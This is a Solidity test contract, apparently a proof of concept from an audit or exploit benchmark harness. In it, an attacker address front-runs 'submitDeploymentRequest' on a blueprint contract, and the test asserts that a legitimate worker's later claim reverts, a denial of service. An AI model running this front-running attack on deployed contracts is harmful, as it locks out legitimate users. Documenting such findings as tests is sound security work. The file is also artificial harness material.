// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L11b1_r2 is ExhibitHarness {
    address private constant ATTACKER = address(0xBEEF);
    address private constant WORKER1 = address(0x1111);
    address private constant WORKER2 = address(0x2222);

    function _makeRequest(bytes32 pid) private returns (bytes32) {
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);
        _attacker(ATTACKER);

        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");
        bytes32 req1 = _makeRequest(pid1);
        bytes32 req2 = _makeRequest(pid2);

        // Legitimate worker claims request 1 before the attack.
        vm.prank(WORKER1);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legitimate claim before attack should succeed");

        // Attacker front-runs and claims request 2.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Fresh legitimate worker cannot claim request 2 anymore.
        vm.prank(WORKER2);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legitimate claim after attack should revert");
    }
}

